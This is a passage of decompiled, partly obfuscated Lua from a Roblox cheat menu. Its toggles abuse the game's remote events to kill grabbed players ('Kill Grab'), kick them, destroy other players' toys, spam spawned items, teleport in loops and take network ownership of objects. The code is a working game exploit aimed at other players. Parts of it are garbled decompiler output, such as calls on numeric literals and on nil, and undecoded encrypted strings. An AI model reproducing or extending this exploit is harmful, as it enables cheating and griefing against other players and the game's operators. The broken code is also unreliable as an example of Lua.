            ["Flag"] = "RemoveLegs",
            ["Callback"] = function(arg1_52, ...)
                d = arg1_52;
                r95 = d;
                
                local function r96(arg1_53, ...)
                    r97 = arg1_53;
                    d = r93;
                    
                    if d then
                        g = "Disconnect";
                        d = r93;
                        
                        d[g](d);
                    end;
                    
                    g = r25;
                    d = g.Heartbeat;
                    
                    r93 = d.Connect(d, function(...)
                        if not r95 then
                            return;
                        end;
                        
                        h = r97 or r26.Character;
                        
                        if not h then
                            return;
                        end;
                        
                        e = r16;
                        
                        e = h.FindFirstChild(h, "Humanoid");
                        v1 = h.FindFirstChild(h, "HumanoidRootPart");
                        
                        if not e or not v1 then
                            return;
                        end;
                        
                        u = h.FindFirstChild(h, "Right Leg");
                        g = u;
                        
                        if u then
                            if g then
                                workspace.FallenPartsDestroyHeight = -10;
                                
                                e.ChangeState(e, Enum.HumanoidStateType.GettingUp);
                                
                                d = r37;
                                
                                if d.FindFirstChild(d, "CharacterEvents") then
                                    d = r37.CharacterEvents;
                                    
                                    v9 = d.FindFirstChild(d, "RagdollRemote");
                                    
                                    if v9 then
                                        v9.FireServer(v9, v1, 1);
                                    end;
                                end;
                                
                                task.wait(.2);
                                
                                if u then
                                end;
                            end;
                            
                            e.HipHeight = 2;
                            workspace.FallenPartsDestroyHeight = -500;
                            
                            return;
                        else
                            g = d;
                        end; 
                    end);
                    
                    return; 
                end;
                
                onCharacterAdded = function(arg1_54, ...)
                    r98 = arg1_54;
                    g = r95;
                    
                    if not g then
                        return;
                    end;
                    
                    d = r98.ChildAdded;
                    
                    d.Connect(d, function(arg1_55, ...)
                        h = arg1_55;
                        e = h.Name == "Right Leg";
                        
                        if e or h.Name == "Left Leg" then
                            if r95 then
                                r96(r98);
                            end;
                        end;
                        
                        return; 
                    end);
                    
                    d = r98.ChildRemoved;
                    
                    d.Connect(d, function(arg1_56, ...)
                        h = arg1_56;
                        e = h.Name == "Right Leg";
                        
                        if e or h.Name == "Left Leg" then
                            d = r98;
                            
                            e = d.FindFirstChild(d, "Humanoid");
                            
                            if e then
                                e.HipHeight = 2;
                            end;
                        end;
                        
                        return; 
                    end);
                    
                    r96(r98);
                    
                    return; 
                end;
                u = r95;
                
                if u then
                    g = r26.Character;
                end;
                
                d = d;
                
                if u then
                    onCharacterAdded(r26.Character);
                end;
                
                g = r95;
                
                if g then
                    g = r26.CharacterAdded;
                    
                    r94 = g.Connect(g, function(arg1_57, ...)
                        if B[vm7] then
                            onCharacterAdded(arg1_57);
                        end;
                        
                        return; 
                    end);
                else
                    if not r95 then
                        if r93 then
                            g = r93;
                            
                            g.Disconnect(g);
                        end;
                        
                        if r94 then
                            u = r94;
                            
                            u.Disconnect(u);
                        end;
                        
                        workspace.FallenPartsDestroyHeight = -500;
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Banana v2   <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">EAT BANANA</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_58, ...)
                h = arg1_58;
                r99 = false;
                r100 = 0;
                r99 = h;
                
                if h then
                    task.spawn(function(...)
                        while r99 do
                            
                            h = tick();
                            d = h - r100 < .2;
                            
                            if d then
                                
                                v2 = r15("\xf1\x84\xb7\xbe4\xbd\xc3j\xee", 22457190901977);
                                d = r25[r16[v2]];
                                
                                d.Wait(d);
                            end;
                            
                            r100 = h;
                            v2 = workspace;
                            v9 = {
                                v2.GetChildren(v2)
                            };
                            v1 = v2[2];
                            e = v2[1];
                            
                            for u, v9 in ipairs(k(v9)) do
                                v2 = u;
                                r101 = v9;
                                
                                if r101.Parent.Name == r26.Name .. "SpawnedInToys" then
                                    
                                end;
                                
                                v15 = "\xbd\x84\x82YQ";
                                j = r101;
                                
                                N = r15(v15, 34457310150317);
                                P = r16[N];
                                
                                R = j.IsA(j, P);
                                
                                if R then
                                    P = r101.Name == "FoodBanana";
                                    g = P and P.FindFirstChild(P, "HoldPart");
                                    d = h;
                                end;
                                
                                d = h;
                                
                                if R then
                                    v4 = r101.HoldPart;
                                    
                                    r102 = v4.FindFirstChild(v4, "HoldItemRemoteFunction");
                                    
                                    if r102 then
                                        pcall(function(...)
                                            d = r102;
                                            
                                            d.InvokeServer(d, r101, r26.Character);
                                            
                                            return; 
                                        end);
                                    end;
                                    
                                    task.wait(.01);
                                    r103 = v4.FindFirstChild(v4, "DropItemRemoteFunction");
                                    
                                    if r103 then
                                        pcall(function(...)
                                            d = r103;
                                            
                                            d.InvokeServer(d, r101, CFrame.new(0, -500, 0), Vector3.new(0, 97.69, 0));
                                            
                                            return; 
                                        end);
                                    end;
                                end;
                                
                                P = r101;
                                H = {
                                    P.GetChildren(P)
                                };
                                R = P[3];
                                
                                for R, H in P[1], ipairs(k(H)) do
                                    P = R;
                                    r104 = H;
                                    N = r104;
                                    
                                    v15 = N.IsA(N, "Model");
                                    
                                    if v15 then
                                        v12 = r104.Name == "FoodBanana";
                                        
                                        if v12 then
                                            v12 = r104;
                                            
                                            N = v12.FindFirstChild(v12, "HoldPart");
                                        end;
                                        
                                        d = h;
                                        g = v12;
                                    end;
                                    
                                    d = h;
                                    
                                    if v15 then
                                        if r104.Parent.Name == r26.Name .. "SpawnedInToys" then
                                            
                                        else
                                            X = r104.HoldPart;
                                            
                                            r105 = X.FindFirstChild(X, "HoldItemRemoteFunction");
                                            
                                            if r105 then
                                                pcall(function(...)
                                                    d = r105;
                                                    
                                                    d.InvokeServer(d, r104, r26.Character);
                                                    
                                                    return; 
                                                end);
                                            end;
                                            
                                            task.wait(.01);
                                            r106 = X.FindFirstChild(X, "DropItemRemoteFunction");
                                            
                                            if r106 then
                                                pcall(function(...)
                                                    d = r106;
                                                    
                                                    d.InvokeServer(d, r104, CFrame.new(0, -500, 0), Vector3.new(0, 97.69, 0));
                                                    
                                                    return; 
                                                end);
                                            end;
                                        end;
                                    else
                                        
                                    end; 
                                end; 
                            end;
                            
                            g = r25.Heartbeat;
                            
                            g.Wait(g); 
                        end;
                        
                        return; 
                    end);
                end;
                
                r100 = 0;
                
                return; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Paint \t <font face=\"GothamBlack\" color=\"rgb(255, 105, 180)\">PAINT</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiPaintToggle",
            ["Callback"] = function(arg1_59, ...)
                if arg1_59 then
                    deletePaintParts = function(...)
                        d = pairs;
                        v1 = workspace;
                        v1 = "pairs";
                        
                        for e, v2 in d(v1.GetDescendants(v1)) do
                            u = e;
                            
                            if v2.Name == "PaintPlayerPart" then
                                v2.Destroy(v2);
                            end; 
                        end;
                        
                        return; 
                    end;
                    
                    deletePaintParts();
                    
                    d = r107;
                    
                    if d then
                        d = r107;
                        
                        d.Disconnect(d);
                    end;
                    
                    d = workspace.DescendantAdded;
                    
                    r107 = d.Connect(d, function(arg1_60, ...)
                        h = arg1_60;
                        d = h.Name == "PaintPlayerPart";
                        
                        if d then
                            task.wait();
                            h.Destroy(h);
                        end;
                        
                        return; 
                    end);
                else
                    if r107 then
                        d = r107;
                        
                        d.Disconnect(d);
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateSection(vm45, "Stability");
        
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Lag      <font face=\"GothamBlack\" color=\"rgb(0, 255, 0)\">MOVEMENT</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiLag",
            ["Callback"] = function(arg1_61, ...)
                d = r26;
                
                e = d.FindFirstChild(d, "PlayerScripts");
                
                if e then
                    
                    v1 = e.FindFirstChild(e, "CharacterAndBeamMove");
                    
                    if v1 then
                        v1.Enabled = not arg1_61;
                    end;
                end;
                
                return; 
            end
        });
        
        r108 = false;
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Void      <font face=\"GothamBlack\" color=\"rgb(25, 25, 25)\">D\xcc\xb6I\xcc\xb6E</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiVoid",
            ["Callback"] = function(arg1_62, ...)
                h = arg1_62;
                r108 = h;
                
                if h then
                    workspace.FallenPartsDestroyHeight = -100000;
                    
                    task.spawn(function(...)
                        while r108 do
                            v1 = r15;
                            d = r26.Character;
                            h = task.wait;
                            g = d;
                            e = g and d.FindFirstChild(d, "HumanoidRootPart");
                            
                            if e then
                                g = e.Position.Y < -500;
                            end;
                            
                            if e then
                                
                                e.CFrame = CFrame.new(2, -7, -4);
                            end;
                            
                            task.wait(.2); 
                        end;
                        
                        return; 
                    end);
                else
                    workspace.FallenPartsDestroyHeight = -100;
                end;
                
                return; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateSection(vm45, "Anti Character");
        
        r109 = "StickyPartsTouchDetection";
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Sticky     <font face=\"GothamBlack\" color=\"rgb(180, 0, 255)\">CHARACTER</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiStickyToggle",
            ["Callback"] = function(arg1_63, ...)
                d = r26;
                
                e = d.WaitForChild(d, "PlayerScripts");
                
                if arg1_63 then
                    
                    v1 = e.FindFirstChild(e, r109);
                    
                    if v1 then
                        v1.Disabled = true;
                    end;
                else
                    
                    v1 = g.FindFirstChild(g, r109);
                    
                    if v1 then
                        v1.Destroy(v1);
                    end;
                    
                    d = r37;
                    
                    g = d.FindFirstChild(d, r109);
                    
                    if g then
                        g = g;
                        
                        g.Clone(g).Parent = g;
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateSection(vm45, "Anti Blobman");
        
        r110 = false;
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Blobman   <font face=\"GothamBlack\" color=\"rgb(255, 100, 100)\">PROTECT</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiBlobman",
            ["Callback"] = function(arg1_64, ...)
                h = arg1_64;
                r110 = h;
                
                if h then
                    task.spawn(function(...)
                        while r110 do
                            v1 = game;
                            
                            u = v1.GetService(v1, "Players");
                            v1 = {
                                u.GetPlayers(u)
                            };
                            v1 = u[1];
                            e = u[3];
                            
                            for e, v2 in v1, ipairs(k(v1)) do
                                u = e;
                                d = v2 ~= game.Players.LocalPlayer;
                                
                                if d then
                                    d = workspace;
                                    
                                    v9 = d.FindFirstChild(d, v2.Name .. "SpawnedInToys");
                                    
                                    if v9 then
                                        H = v9.GetChildren;
                                        R = H[3];
                                        
                                        for R, H in H[1], ipairs(H(v9)) do
                                            P = R;
                                            
                                            if H.IsA(H, "Model") and H.Name == "CreatureBlobman" then
                                                H.Destroy(H);
                                            end; 
                                        end;
                                    end;
                                end; 
                            end;
                            
                            task.wait(.2); 
                        end;
                        
                        return; 
                    end);
                else
                end;
                
                return; 
            end
        });
        
        vm45 = invTab;
        
        vm45.CreateSection(vm45, "Anti Loop");
        
        r111 = false;
        r113 = Vector3.new(264, -7, 440);
        vm88 = invTab;
        
        vm88.CreateToggle(vm88, {
            ["Name"] = "Anti Loop Ownership    <font face=\"GothamBlack\" color=\"rgb(255, 150, 50)\">HOUSE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiLoopOwnership",
            ["Callback"] = function(arg1_65, ...)
                h = arg1_65;
                r111 = h;
                
                if r112 then
                    g = r112;
                    
                    g.Disconnect(g);
                end;
                
                if h then
                    e = r26.Character;
                    
                    if e then
                        
                        v1 = e.FindFirstChild(e, "HumanoidRootPart");
                    end;
                    
                    d = h;
                    
                    if e then
                        
                        e.CFrame = CFrame.new(r113);
                    end;
                    
                    u = r25.Heartbeat;
                    
                    r112 = u.Connect(u, function(...)
                        v9 = 10470573806347;
                        d = r26[r16[B[u]("'bvKL\x18b\xcf\xff", v9)]];
                        e = d and d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if e then
                            
                            e.CFrame = CFrame.new(r113);
                        end;
                        
                        return; 
                    end);
                end;
                
                return; 
            end
        });
        
        vm88 = r26.CharacterAdded;
        
        vm88.Connect(vm88, function(arg1_66, ...)
            h = arg1_66;
            
            if r111 then
                task.wait(.05);
                h.WaitForChild(h, "HumanoidRootPart").CFrame = CFrame.new(r113);
            end;
            
            return; 
        end);
        
        vm88 = invTab;
        
        vm88.CreateToggle(vm88, {
            ["Name"] = "Anti Loop Ownership V2   <font face=\"GothamBlack\" color=\"rgb(57,255,90)\">TELEPORT EVERYWHERE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiLoopV2",
            ["Callback"] = function(arg1_67, ...)
                h = arg1_67;
                r114 = {
                    Vector3.new(264, -7, 440),
                    Vector3.new(0, 50, 0),
                    Vector3.new(-500, 20, -500),
                    Vector3.new(500, 20, 500),
                    Vector3.new(0, 100, 0),
                    Vector3.new(264, 50, 440)
                };
                
                if nil then
                    nil.Disconnect(nil);
                end;
                
                g = _G;
                
                g.AntiLoopV2Enabled = h;
                
                if h then
                    u = r26.Character;
                    
                    if u then
                        
                        g = u.FindFirstChild(u, "HumanoidRootPart");
                    end;
                    
                    d = {
                        Vector3.new(264, -7, 440),
                        Vector3.new(0, 50, 0),
                        Vector3.new(-500, 20, -500),
                        Vector3.new(500, 20, 500),
                        Vector3.new(0, 100, 0),
                        Vector3[r16[X]](264, P, H)
                    };
                    
                    if u then
                        
                        u.CFrame = CFrame.new(Vector3.new(264, -7, 440));
                    end;
                    
                    g = r25.Heartbeat;
                    
                    e = g.Connect(g, function(...)
                        d = r26.Character;
                        g = d;
                        e = g and d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if e then
                            v4 = r15;
                            g = _G.AntiLoopV2Enabled;
                        end;
                        
                        if e then
                            v4 = r15;
                            
                            e.CFrame = CFrame.new(r114[math.random(1, #r114)] + Vector3.new(math.random(-10, 10), 0, math.random(-10, 10)));
                        end;
                        
                        return; 
                    end);
                end;
                
                return; 
            end
        });
        
        vm88 = r26.CharacterAdded;
        
        vm88.Connect(vm88, function(arg1_68, ...)
            h = arg1_68;
            
            if _G.AntiLoopV2Enabled then
                task.wait(.05);
                h.WaitForChild(h, "HumanoidRootPart").CFrame = CFrame.new(teleportPositions[math.random(1, #teleportPositions)]);
            end;
            
            return; 
        end);
        
        r115 = false;
        r117 = {};
        vm88 = invTab;
        
        vm88.CreateToggle(vm88, {
            ["Name"] = "Anti BlobKill    <font face=\"GothamBlack\" color=\"rgb(255, 100, 255)\">FOOD</font>    <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiBlobKill",
            ["Callback"] = function(arg1_69, ...)
                r115 = arg1_69;
                g = game;
                g = game;
                
                r119 = g.GetService(g, "ReplicatedStorage");
                g = game;
                r120 = g.GetService(g, "Players").LocalPlayer;
                r122 = 0;
                r123 = 0.5;
                gethrp = function(...)
                    g = r120;
                    
                    if g.Character then
                        d = r120.Character;
                        
                        h = d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if h then
                            d = g;
                            r121 = d;
                        end;
                    end;
                    
                    return r121; 
                end;
                spawnfood = function(...)
                    g = canSpawn;
                    
                    if not g() then
                        return;
                    end;
                    
                    if tick() - r122 < r123 then
                        return;
                    end;
                    
                    r122 = tick();
                    
                    if not r121 then
                        return;
                    end;
                    
                    d = r119.MenuToys.SpawnToyRemoteFunction;
                    
                    d.InvokeServer(d, unpack({
                        "FoodHamburger",
                        r121.CFrame * CFrame.new(5, 0, 5),
                        Vector3.new(0, 33.088, 0)
                    }));
                    
                    return; 
                end;
                hold = function(arg1_70, ...)
                    h = arg1_70;
                    g = not h or not h.Parent;
                    
                    if g then
                        return;
                    end;
                    
                    e = h.FindFirstChild(h, "HoldPart");
                    
                    if not e then
                        return;
                    end;
                    
                    d = e.HoldItemRemoteFunction;
                    
                    d.InvokeServer(d, unpack({
                        h,
                        r120.Character
                    }));
                    
                    d = e.DropItemRemoteFunction;
                    
                    d.InvokeServer(d, unpack({
                        h,
                        CFrame.new(-128.375, -10.35, 72.18),
                        Vector3.new(0, 154.777, 0)
                    }));
                    
                    return; 
                end;
                findFoodInAllFolders = function(...)
                    g = "getAllPalletFolders";
                    v1 = 408[3];
                    
                    for v1, v9 in 408[1], ipairs(Env[g]()) do
                        v2 = v1;
                        H = v9.GetChildren;
                        R = H[3];
                        
                        for R, H in H[1], ipairs(H(v9)) do
                            P = R;
                            
                            if H.Name == "FoodHamburger" then
                                return H;
                            else
                                
                            end; 
                        end; 
                    end;
                    
                    return nil; 
                end;
                watchFoodFolder = function(arg1_71, ...)
                    h = arg1_71;
                    g = not h or r117[h];
                    
                    if g then
                        return;
                    end;
                    
                    g = h.ChildAdded;
                    
                    r117[h] = g.Connect(g, function(arg1_72, ...)
                        h = arg1_72;
                        v1 = h.Name;
                        
                        if v1 == "FoodHamburger" and not r118 then
                            d = arg1_72;
                            r118 = d;
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                
                if r116 then
                    g = r116;
                    
                    g.Disconnect(g);
                end;
                
                N = r117;
                X = false[3];
                H = false[2];
                
                for X, N in pairs(N) do
                    R = X;
                    
                    if N then
                        N.Disconnect(N);
                    end; 
                end;
                
                r117 = {};
                
                if r115 then
                    N = v12[2];
                    X = v12[1];
                    
                    for v15, v12 in ipairs(getAllPalletFolders()) do
                        P = v15;
                        
                        watchFoodFolder(v12); 
                    end;
                    
                    task.spawn(function(...)
                        while r115 do
                            
                            u = r15("T?\x89\x82", 33754931707238);
                            
                            task[r16[u]](2);
                            
                            e = u[2];
                            u = u[1];
                            
                            for v1, v9 in ipairs(getAllPalletFolders()) do
                                v2 = v1;
                                
                                watchFoodFolder(v9); 
                            end; 
                        end;
                        
                        return; 
                    end);
                    
                    P = g.GetService(g, "RunService").Heartbeat;
                    r116 = P.Connect(P, function(...)
                        gethrp();
                        
                        if not r118 or not r118.Parent then
                            
                            r118 = findFoodInAllFolders();
                            
                            if not r118 then
                                spawnfood();
                            end;
                        else
                            hold(r118);
                        end;
                        
                        return; 
                    end);
                    
                    spawnfood();
                end;
                
                return; 
            end
        });
        
        vm88 = GrabLinesTab;
        
        vm88.CreateLabel(vm88, "Grab", "Hand");
        
        r124 = false;
        vm66 = GrabLinesTab;
        
        vm66.CreateToggle(vm66, {
            ["Name"] = "Kill Grab\t <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">KILL</font>\t<font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "KillGrabToggle",
            ["Callback"] = function(arg1_73, ...)
                if arg1_73 then
                    if r124 then
                        return;
                    end;
                    
                    r124 = true;
                    
                    r125 = coroutine.create(function(...)
                        while r124 do
                            pcall(function(...)
                                d = workspace;
                                v1 = r15;
                                h = "GrabParts";
                                
                                h = d.FindFirstChild(d, h);
                                e = h and h.FindFirstChild(h, "GrabPart");
                                v1 = e and e.FindFirstChildOfClass(e, "WeldConstraint");
                                u = v1 and v1.Part1;
                                v2 = u and u.FindFirstAncestorOfClass(u, "Model");
                                v9 = v2 and v2.FindFirstChild(v2, "Humanoid");
                                
                                if v9 then
                                    task.wait(.4);
                                    
                                    v9.Health = 0;
                                end;
                                
                                return; 
                            end);
                            
                            v1 = r15;
                            
                            task.wait(); 
                        end;
                        
                        return; 
                    end);
                    
                    coroutine.resume(r125);
                else
                    r124 = false;
                end;
                
                return; 
            end
        });
        
        getgenv().NoclipGrabConnection = nil;
        
        vm66 = GrabLinesTab;
        
        vm66.CreateToggle(vm66, {
            ["Name"] = "Noclip Grab\t  <font face=\"GothamBlack\" color=\"rgb(0,150,255)\">NOCLIP</font>\t<font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER & OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ToggleNoclipGrab",
            ["Callback"] = function(arg1_74, ...)
                v1 = r16;
                
                if getgenv().NoclipGrabConnection then
                    d = getgenv().NoclipGrabConnection;
                    
                    d.Disconnect(d);
                    
                    getgenv().NoclipGrabConnection = nil;
                end;
                
                local function r126(...)
                    d = workspace;
                    
                    h = d.FindFirstChild(d, "GrabParts");
                    
                    if not h then
                        return nil;
                    end;
                    
                    e = h.FindFirstChild(h, "GrabPart");
                    
                    if not e then
                        return nil;
                    end;
                    
                    v1 = e.FindFirstChild(e, "WeldConstraint") or e.FindFirstChild(e, "Weld");
                    d = not v1;
                    
                    if d then
                        return nil;
                    end;
                    
                    d = d;
                    
                    return v1.Part1 and v1.Part1.Parent or nil; 
                end;
                
                if not arg1_74 then
                    
                    v1 = r126();
                    
                    if v1 then
                        v4 = v1.GetDescendants;
                        v9 = {
                            v4(v1)
                        };
                        u = v4[2];
                        v9 = v4[1];
                        
                        for v2, j in ipairs(k(v9)) do
                            v4 = v2;
                            
                            if j.IsA(j, "BasePart") and not j.Anchored then
                                j.CanCollide = true;
                            end; 
                        end;
                    end;
                    
                    return;
                end;
                
                u = r25.Heartbeat;
                
                getgenv().NoclipGrabConnection = u.Connect(u, function(...)
                    
                    h = r126();
                    
                    if h then
                        v2 = h.GetDescendants;
                        u = {
                            v2(h)
                        };
                        e = v2[2];
                        u = v2[1];
                        
                        for v1, v9 in ipairs(k(u)) do
                            v2 = v1;
                            
                            if v9.IsA(v9, "BasePart") and not v9.Anchored then
                                v9.CanCollide = false;
                            end; 
                        end;
                    end;
                    
                    return; 
                end);
                
                return; 
            end
        });
        
        getgenv().VoidGrabConnection = nil;
        
        vm66 = GrabLinesTab;
        
        vm66.CreateToggle(vm66, {
            ["Name"] = "kick Grab \t<font face=\"GothamBlack\" color=\"rgb(70,70,70)\">KICK</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP++</font>   <font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER)</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ToggleVoidGrab",
            ["Callback"] = function(arg1_75, ...)
                if getgenv().VoidGrabConnection then
                    d = getgenv().VoidGrabConnection;
                    
                    d.Disconnect(d);
                    
                    getgenv().VoidGrabConnection = nil;
                end;
                
                if not arg1_75 then
                    return;
                end;
                
                r128 = 0;
                r129 = .01;
                v2 = r25.Heartbeat;
                
                getgenv().VoidGrabConnection = v2.Connect(v2, function(arg1_76, ...)
                    h = arg1_76;
                    v4 = 28117087253285;
                    d = r26[r16[r15("X4\xad4[\x05\x84\x9d\x8a", v4)]];
                    g = d;
                    v1 = g and d.FindFirstChild(d, "Torso");
                    
                    if not v1 then
                        return;
                    end;
                    
                    d = Workspace;
                    
                    u = d.FindFirstChild(d, "GrabParts");
                    
                    if not u then
                        return;
                    end;
                    
                    d = ipairs;
                    P = u.GetChildren;
                    R = {
                        P(u)
                    };
                    v4 = P[2];
                    j = P[3];
                    
                    for j, H in d(k(g)) do
                        P = j;
                        N = "GrabPart";
                        
                        if H.Name ~= N then
                            
                        end;
                        
                        d = H.FindFirstChildOfClass(H, "WeldConstraint");
                        
                        if not d or not d.Part1 then
                            
                        else
                            N = d.Part1;
                            d = ipairs;
                            A = r24;
                            r = {
                                A.GetPlayers(A)
                            };
                            Y = A[3];
                            v14 = A[2];
                            
                            for Y, r in d(k(r)) do
                                A = Y;
                                
                                if r ~= r26 and (r.Character and N.IsDescendantOf(N, r.Character)) then
                                    v15 = r;
                                else
                                    
                                end; 
                            end;
                            
                            if not nil then
                                
                            end;
                            
                            v14 = d;
                            Y = nil.Character;
                            f = Y;
                            
                            if Y then
                                Y = nil.Character;
                                
                                f = Y.FindFirstChild(Y, "HumanoidRootPart");
                                
                                P, X = j(g, j);
                                
                                while P do
                                    
                                    H = j(R, j);
                                    r130 = X;
                                    
                                    if B[d] and B[d].Name == r15 then
                                        if arg1_76 + 1 > PalletAmount then
                                            pcall(function(...)
                                                d = DeleteToyRE;
                                                
                                                d.FireServer(d, B[d]);
                                                
                                                return; 
                                            end);
                                            
                                            r24[B[d]] = nil;
                                        end;
                                    end; 
                                end;
                                
                                u, v4 = tick()(v1, d.FindFirstChild(d, "GrabParts"));
                                
                                if u then
                                    
                                    v9 = v2(v1, d.FindFirstChild(d, "GrabParts"));
                                    X = {
                                        ipairs(v4.GetChildren(v4))
                                    };
                                    P = X[3];
                                    R = X[2];
                                    
                                    j = ipairs(v4.GetChildren(v4));
                                end;
                                
                                return;
                            end;
                        end; 
                    end;
                    
                    d = d;
                    
                    if not false and (r127 and not 18053443625174.FindFirstChild(18053443625174, "EndGrabEarly")) then
                        r127.Parent = r37.GrabEvents;
                    end;
                    
                    return; 
                end);
                
                return; 
            end
        });
        
        vm66 = GrabLinesTab;
        
        vm66.CreateParagraph(vm66, {
            ["Title"] = "<font face=\"GothamBlack\" color=\"rgb(255,255,255)\">Credits</font>",
            ["Content"] = "Thanks to <b>netherlandson_top0</b> for creating this kick Grab and sharing it."
        });
        
        RagdollGrab = false;
        scriptRagdollGrabToy = nil;
        ragdollGrabMonitor = nil;
        RAGDOLLGRAB_UNIQUE_ID = nil;
        isRagdollGrabRespawning = false;
        UpdateRagdollGrabPalletMenu = function(...)
            task.spawn(function(...)
                d = r26;
                h = "PlayerGui";
                
                h = d.FindFirstChild(d, h);
                
                if not h then
                    return;
                end;
                
                e = h.FindFirstChild(h, "MenuGui");
                
                if not e or (not scriptRagdollGrabToy or not 20202201179327.FindFirstChild(20202201179327, "ScriptRagdollID")) then
                    return;
                end;
                
                v1 = e.Menu.TabContents.ToyDestroy.Contents;
                v2 = {};
                j = BackPack;
                v9 = j[2];
                j = j[1];
                
                for v4, P in ipairs(j.GetChildren(j)) do
                    R = v4;
                    
                    if P.Name == "RagdollGrab" or P.Name == "PalletLightBrown" then
                        table.insert(v2, P);
                    end; 
                end;
                
                R = P[3];
                
                for R, H in P[1], ipairs(v2) do
                    P = R;
                    
                    if H.FindFirstChild(H, "ScriptRagdollID") and H.ScriptRagdollID.Value == scriptRagdollGrabToy.ScriptRagdollID.Value then
                        v9 = R;
                    else
                        
                    end; 
                end;
                
                if 0 == 0 then
                    return;
                end;
                
                v4 = 0;
                N = v1.GetChildren;
                X = {
                    N(v1)
                };
                H = N[3];
                
                for H, X in N[1], ipairs(k(X)) do
                    j = H;
                    d = ipairs;
                    
                    if X.Name == "PalletLightBrown" and X.FindFirstChild(X, "ViewItemButton") then
                        v15 = 0 + 1 == 0;
                        
                        if v15 then
                            v15 = X.ViewItemButton;
                            
                            v15.Text = "Ragdoll Grab (DO NOT DELETE)";
                            v15.TextScaled = true;
                            
                            if v15.FindFirstChild(v15, "LowResImage") then
                                v15.LowResImage.Image = "";
                                
                                break;
                            end;
                            
                            return;
                        else
                        end;
                    end; 
                end;
                
                return; 
            end);
            
            return; 
        end;
        PrepareRagdollGrab = function(...)
            if scriptRagdollGrabToy or isRagdollGrabRespawning then
                return;
            end;
            
            isRagdollGrabRespawning = true;
            u = BackPack;
            v2 = {
                u.GetChildren(u)
            };
            v1 = u[3];
            
            for v1, v2 in u[1], ipairs(k(v2)) do
                u = v1;
                r131 = v2;
                
                if r131.Name == "RagdollGrab" then
                    pcall(function(...)
                        v4 = 25532964630129;
                        d = r37[r16[r15("R'\x100L\x92\x07\x16", v4)]].DestroyToy;
                        
                        d.FireServer(d, r131);
                        
                        return; 
                    end);
                end; 
            end;
            
            g = v6;
            
            h = g.GenerateGUID(g, false);
            r132 = r37.MenuToys.SpawnToyRemoteFunction;
            
            for z = 1, 3 do
                v4 = v1;
                R = r26.Character;
                g = r133;
                
                if R then
                    R = r26.Character;
                    
                    g = R.FindFirstChild(R, "Head");
                end;
                
                r133 = g;
                
                if not r133 then
                    task.wait(0.5);
                end;
                
                task.spawn(function(...)
                    P = 2130061444063;
                    d = r132;
                    v1 = r15;
                    v1 = CFrame[r16[r15("\xcd\xe9\n", P)]];
                    
                    d.InvokeServer(d, "PalletLightBrown", v1(r133.Position + Vector3.new(0, 1, 0), r133.Position) * CFrame.Angles(math.pi, 0, 0), Vector3.new(0, 0, 0));
                    
                    return; 
                end);
                
                g = BackPack.ChildAdded;
                
                g.Connect(g, function(arg1_77, ...)
                    h = arg1_77;
                    v1 = r16;
                    d = h.Name == "PalletLightBrown";
                    
                    if d then
                        d = arg1_77;
                        r134 = d;
                    end;
                    
                    return; 
                end);
                
                H = tick();
                g = r134 or tick() - H > 8;
                
                task.wait();
                
                N = r134;
                
                if N then
                    d = true;
                    
                    if N then
                        P.Disconnect(P);
                        
                        X = r134;
                        
                        if X then
                            
                            g = X.FindFirstChild(X, "ScriptRagdollID");
                            
                            if g then
                                g = X.ScriptRagdollID;
                                
                                g.Destroy(g);
                            end;
                            
                            N = Instance.new("StringValue");
                            
                            N.Name = "ScriptRagdollID";
                            v15 = g.GenerateGUID(g, false);
                            
                            N.Value = v15;
                            N.Parent = X;
                            X.Name = "RagdollGrab";
                            
                            t = r15;
                            v12 = 5;
                            r135 = X.WaitForChild(X, "SoundPart", v12);
                            
                            if r135 then
                                task.spawn(function(...)
                                    h = RagdollGrab;
                                    g = v1 and r135.Parent;
                                    
                                    while not h do
                                        if g then
                                            e = r135;
                                            v1 = "FindFirstChild";
                                            
                                            if not e[v1](e, "PartOwner") or r135.PartOwner.Value ~= r26.Name then
                                                d = r37.GrabEvents.SetNetworkOwner;
                                                
                                                d.FireServer(d, r135, r135.CFrame);
                                            end;
                                            
                                            task.wait(.1);
                                        end;
                                        
                                        return; 
                                    end;
                                    
                                    v1 = r135;
                                    g = v1 and r135.Parent;
                                    d = X; 
                                end);
